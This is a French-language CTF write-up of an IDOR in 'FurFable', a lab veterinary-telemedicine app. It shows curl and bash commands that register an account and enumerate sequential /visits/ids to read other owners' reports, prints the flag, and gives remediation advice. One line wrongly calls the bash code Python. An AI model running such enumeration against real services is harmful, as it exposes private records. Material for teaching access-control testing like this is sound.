---
title: "HackTheWeb CTF 2026 : FurFable (Web, IDOR)"
description: "Des comptes-rendus de consultation servis par un id séquentiel sans contrôle du propriétaire."
date: 2026-12-10 16:00:00 +0000
categories: [Writeups, HackTheWeb CTF 2026]
hidden: true
tags: [ctf, hacktheweb, web, idor, broken-access-control]
---

## Résumé du challenge

| Attribut | Détails |
|:---|:---|
| **Événement** | [HackTheWeb CTF 2026](https://peshawarpentesters.org/) |
| **Catégorie** | Web / Broken Access Control (IDOR) |
| **Difficulté** | Facile (100 pts) |
| **Plateforme** | WebVerse Labs |
| **Flag** | `WEBVERSE{f7563bd5f97112219a4bfb6a08fd933b}` |
| **Résolu par** | **0xR3v3ng3r** |

---

![FurFable : aperçu](/assets/img/posts/hacktheweb/hacktheweb-furfable-01-brief.svg){: .shadow .rounded-10 }


### IDOR sur les comptes-rendus de consultation

**Présentation.** FurFable est une plateforme de télémédecine vétérinaire : on prend une consult
vidéo et on reçoit un compte-rendu écrit, consultable « depuis un simple lien ». Briefing : *« It's
a little too trusting about which summary that link will open. »*

**Reconnaissance.** L'accès nécessite un compte. On s'inscrit (mécanique prévue du challenge), ce
qui ouvre une session, puis on repère la liste de nos visites :

```bash
curl -s -c cj -b cj -X POST "$BASE/register" \
  --data-urlencode "email=rev$RANDOM@test.local" --data-urlencode "password=pass123456" \
  --data-urlencode "name=Rev" --data-urlencode "pet_name=Rex" >/dev/null
curl -s -b cj "$BASE/visits" | grep -oE '/visits/[0-9]+'
# /visits/14   (mon compte-rendu)
```

**Analyse de la vulnérabilité.** Le compte-rendu s'ouvre via `/visits/<id>` avec un **id numérique
séquentiel**. La route ne vérifie pas que la visite appartient à l'utilisateur connecté : en
faisant varier l'id, on lit les comptes-rendus d'autres propriétaires (IDOR).

**Exploitation.** On énumère les ids bas (les visites d'autres utilisateurs) :

```bash
for i in $(seq 1 30); do
  fl=$(curl -s -b cj "$BASE/visits/$i" | grep -oE 'WEBVERSE\{[^}]*\}')
  [ -n "$fl" ] && { echo "visits/$i -> $fl"; break; }
done
# visits/4 -> WEBVERSE{...}
```

**Exploit.** Le code ci-dessus constitue l'exploit complet de ce challenge (bibliotheque standard de Python uniquement).

**Flag :** `WEBVERSE{f7563bd5f97112219a4bfb6a08fd933b}`

**Logique de la faille.** Comme pour Helper, l'application authentifie l'utilisateur mais n'autorise
pas l'accès à l'objet : le resolver de `/visits/<id>` charge la visite par son seul identifiant,
sans vérifier le propriétaire. L'« enveloppe » de sécurité (il faut un compte pour accéder) donne
une fausse impression de protection, alors que n'importe quel utilisateur authentifié peut lire les
données de tous les autres. L'identifiant séquentiel rend l'exploitation immédiate : il n'y a même
rien à deviner, on compte de 1 à N.

**Remédiation.** Lier chaque ressource à son propriétaire et le vérifier à l'accès :
`WHERE id = ? AND owner_id = session.user_id`, en renvoyant `404` sinon. Centraliser ce contrôle
pour qu'il s'applique à toutes les routes consommant un id de visite. Des identifiants non
devinables (UUID, ou tokens signés à durée de vie limitée pour les liens partageables) réduisent
l'énumération, mais la vérification d'autorisation côté serveur reste la vraie correction : c'est
elle, et pas l'opacité de l'id, qui empêche l'accès croisé.


![FurFable : exécution](/assets/img/posts/hacktheweb/hacktheweb-furfable-02-run.svg){: .shadow .rounded-10 }

---

*Challenge résolu par **0xR3v3ng3r***
